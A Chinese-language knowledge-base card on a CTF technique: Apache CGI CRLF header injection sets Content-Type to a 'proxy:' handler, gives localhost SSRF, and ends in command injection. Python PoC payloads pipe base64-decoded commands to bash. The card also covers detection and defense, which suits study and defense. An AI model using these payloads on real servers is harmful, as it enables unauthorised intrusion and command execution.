---
id: web-generic-ssrf-apache-cgi-content-type-proxy-localhost-bypass-cmd-injection
title: Apache CGI 响应头 CRLF 注入改 Content-Type 为 proxy:URL：从服务器本机发起内部 SSRF，绕过 Allow from 127.0.0.1 打本地 CGI 命令注入
type: scenario
domain: web
path: web/generic/ssrf
technique: cgi-response-crlf-content-type-proxy-handler-ssrf
tags:
- apache
- cgi
- crlf
- ssrf
- content-type
- localhost-bypass
- command-injection
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1033
  verified_at: '2026-12-10T07:33:25+08:00'
  notes: 已对照原文核对；抽核图09/10/11与正文一致：index.php仅限本地IP、CRLF注入后页面出现Successfully attacked ::1;base64 payload、最终取得flag；卡内双重编码细节原文未展开，按实测记录；worker未读其余图片，本verifier预算内抽核关键5张
url: /docs/web/generic/ssrf/web-generic-ssrf-apache-cgi-content-type-proxy-localhost-bypass-cmd-injection/
draft: false
kb_aliases:
- 'Content-Type: proxy: SSRF'
- Apache CGI CRLF Location 注入
- Content-Type handler 注入
- server-status handler 注入
- 本地 CGI 命令注入
---

## 一句话结论

CGI 脚本把用户输入直接拼进 `Location` 响应头时，可用 `%0d%0a` 注入额外响应头；把 `Content-Type` 改成 Apache handler 名字（如 `server-status`）或 `proxy:http://127.0.0.1/...`，Apache 会按该值执行对应 handler / 发起内部代理请求，从而让仅允许 `127.0.0.1` 访问的本地 CGI（`attack-ip`）收到来自服务器本机的请求，再借该 CGI 的参数拼接实现命令注入。

## 原理

- **CRLF 响应头注入**：`attack-domain.py` 在参数校验失败时打印 `Location: ../?error=Hey {name}, watch it!`，`name` 未过滤换行；`cgi.FieldStorage` 解码 `%0d%0a` 后，`Location` 值中出现 CRLF，后续内容被当作新的响应头解析，攻击者可注入任意头并提前结束头部。
- **Content-Type 被当作 handler**：在该 Apache 配置下，CGI 输出的 `Content-Type` 值若不是一个普通 MIME 类型，而是已注册的 handler 名（如 `server-status`）或 `proxy:http://...`，Apache 会把它当作 handler 处理——`server-status` 直接返回 mod_status 页面，`proxy:URL` 则由 mod_proxy 向该 URL 发起一次内部请求。原文先用 `server-status` 验证 handler 注入成立，再换成 `proxy:http://127.0.0.1/cgi-bin/attack-ip?...`。
- **绕过来源限制**：Apache 配置 `<Location "/cgi-bin/attack-ip">` 只 `Allow from 127.0.0.1/::1`，外部请求被 403；经 `proxy:http://127.0.0.1/...` 由 Apache 自身发起请求，源地址即本机，校验通过。
- **命令注入**：`attack-ip.py` 执行 `os.popen(f'ping -c {count} {ip_address(target)}')`；原文 payload 让 `target` 以 `::1%` 起头，利用 `ip_address` 对 IPv6 zone/scope 的解析把后续内容保留到字符串里，最终进入 shell 的字符串带有 `;`，把后面 `echo <base64> | base64 -d | bash` 作为独立命令执行（把 flag 复制到 Web 目录）。原文用双重 URL 编码保证该 payload 经过代理转发和 CGI 解码后仍以 `%` 起始、`;` 生效；该子步骤的解析细节原文未展开，按实测结果记录。

## 触发条件

- Apache + CGI 环境，CGI 把用户输入写入响应头（本例 `Location`）且未过滤 CRLF。
- 该 Apache 版本/配置下 CGI 的 `Content-Type` 值可触发 handler 或 `proxy:` 代理（原文环境实测）。
- 目标 handler（如本地 CGI）仅允许本机访问，且存在参数拼接类漏洞。
- 攻击者可访问反射 CRLF 的公开 CGI。

## 利用步骤

1. 找到把参数回显进响应头的 CGI（本例 `attack-domain?name=`）。
2. 用 `name=asdf%0d%0aLocation:/as%0d%0aContent-Type:server-status%0d%0a%0d%0a` 验证响应头注入与 handler 触发（返回 server-status）。
3. 把 Content-Type 改为 `proxy:http://127.0.0.1/cgi-bin/attack-ip?name=x&target=<编码后的注入>`，让 Apache 本机请求受保护的 attack-ip。
4. 在 target 中放入 `::1%` + 双重编码的 `; <命令>` payload；attack-ip 的 `ip_address()` 校验通过后，拼接进 `ping -c 1 ...` 的命令在 shell 中执行。
5. 把 flag 写到 Web 可访问路径（本例 `cat /flag* > /var/www/html/flag.txt`），再直接 GET 读取。

## PoC

CRLF + handler 验证：

```python
from requests import get
url = "http://target"
r = get(f"{url}/cgi-bin/attack-domain?target=test&name=asdfasfd%0d%0aLocation:/as%0d%0aContent-Type:server-status%0d%0a%0d%0a")
print(r.text)
```

最终利用（原文核心，双编码辅助函数省略）：

```python
handler = 'proxy:http://127.0.0.1/cgi-bin/attack-ip?name=asfs%26target=::1%25%3b%20echo%20"<base64>"%20|%20base64%20-d%20|%20bash%26dummy='
get(f'{url}/cgi-bin/attack-domain?target=test&name=asdfasfd%0d%0aLocation:/as%0d%0aContent-Type:{handler}%0d%0a%0d%0a')
print(get(f'{url}/flag.txt').text)
```

注入的命令为 `cat /flag* > /var/www/html/flag.txt` 的 base64 解码执行。

## 变体与关联

- CRLF 头注入的其它落点：[[web-generic-crlf-nginx-uri-location-set-cookie]]（Nginx Location 注入改会话）、[[web-generic-crlf-php-fsockopen-host-header-injection]]（出站请求头注入）。
- 本地访问限制的其它绕过：[[web-generic-ssrf-curl-gopher-loopback-admin]]（curl gopher 构造原始请求绕过仅 localhost 管理校验）、[[web-generic-http-smuggling-apache-modproxy-hop-by-hop-drop-xforwarded-spoof]]（mod_proxy 头处理差异）。
- 本卡特有组合：CGI 响应头 CRLF → `Content-Type: proxy:` 内部代理 → 本地 CGI 命令注入；原文另用 `Content-Type: server-status` 验证 handler 注入可行。

## 检测与防御

- 检测：CGI 参数中出现 `%0d%0a`/裸换行并被写入响应头；响应头 `Content-Type` 出现 `proxy:`、`server-status` 等非 MIME 值；Apache 日志中同一客户端先请求公开 CGI、随后本机出现对受保护 CGI 的代理请求。
- 防御：CGI 输出响应头前对用户输入做头字符过滤（拒绝 CR/LF）；不要用用户输入拼接 Location；Apache 层禁用不必要的 handler（mod_status 仅内网/关闭），限制 `proxy:` 型 Content-Type；本地 CGI 的鉴权不要只依赖来源 IP，改用认证令牌；对命令执行参数做严格白名单/转义。
